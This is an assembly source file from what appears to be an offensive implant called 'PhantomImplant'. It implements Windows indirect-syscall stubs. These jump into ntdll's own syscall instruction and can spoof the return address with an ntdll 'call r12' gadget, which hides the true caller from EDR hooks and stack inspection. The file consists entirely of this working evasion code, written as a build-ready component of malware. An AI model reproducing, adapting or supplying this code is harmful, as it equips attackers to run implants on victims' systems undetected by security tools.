; PhantomImplant - Indirect Syscall Assembly Stubs (NASM x64 Win64)
;
; SetSSn:     Saves SSN + syscall instruction address
; RunSyscall: Executes via indirect jmp to ntdll's syscall instruction
;
; Build: nasm -f win64 asm/syscalls.asm -o build/syscalls.obj

BITS 64
DEFAULT REL

section .data
    global wSystemCall
    global qSyscallInsAddress
    global qSpoofGadget

    wSystemCall:        dd 0x0000
    qSyscallInsAddress: dq 0x0000000000000000
    ; ntdll "call r12" gadget address; 0 = run syscalls without spoofing
    qSpoofGadget:       dq 0x0000000000000000

section .text
    global SetSSn
    global RunSyscall

; =============================================
; SetSSn(DWORD dwSSn, PVOID pSyscallInstAddress)
; RCX = SSN, RDX = address of syscall instruction in ntdll
; =============================================
SetSSn:
    xor eax, eax
    mov [rel wSystemCall], eax
    mov [rel qSyscallInsAddress], rax
    mov eax, ecx                        ; eax = SSN
    mov [rel wSystemCall], eax
    mov r8, rdx                         ; r8 = syscall inst address
    mov [rel qSyscallInsAddress], r8
    ret

; =============================================
; RunSyscall(params...)
; Executes indirect syscall - params passed via Windows x64 ABI
; RCX = param1, RDX = param2, R8 = param3, R9 = param4, stack = rest
; =============================================
RunSyscall:
    mov r10, rcx                        ; r10 = param1 (syscall ABI)
    mov eax, [rel wSystemCall]          ; eax = SSN

    ; Spoofed path needs the ntdll "call r12" gadget (set at startup)
    mov r11, [rel qSpoofGadget]
    test r11, r11
    jz .Direct

    ; Plant the ntdll gadget as return address and stash the real caller
    ; return address + nonvolatile r12 in the (callee-owned) shadow space.
    mov r11, [rsp]                      ; caller return address
    mov [rsp + 8], r11                  ; stash return address
    mov [rsp + 16], r12                 ; stash r12
    mov r11, [rel qSpoofGadget]
    mov [rsp], r11                      ; return address -> ntdll "call r12"
    lea r12, .Fixup                     ; r12 = fixup handler
    jmp [rel qSyscallInsAddress]        ; INDIRECT: jmp to ntdll's syscall instruction

.Direct:
    jmp [rel qSyscallInsAddress]        ; no gadget: plain indirect syscall

    ; Reached via: syscall -> ntdll ret -> gadget (call r12) -> .Fixup.
    ; rsp is back at the entry layout: [rsp+8] = real ret, [rsp+16] = old r12.
.Fixup:
    mov r11, [rsp + 8]                  ; original return address
    mov r12, [rsp + 16]                 ; restore nonvolatile r12
    mov [rsp], r11
    ret                                 ; return to caller with NTSTATUS in rax
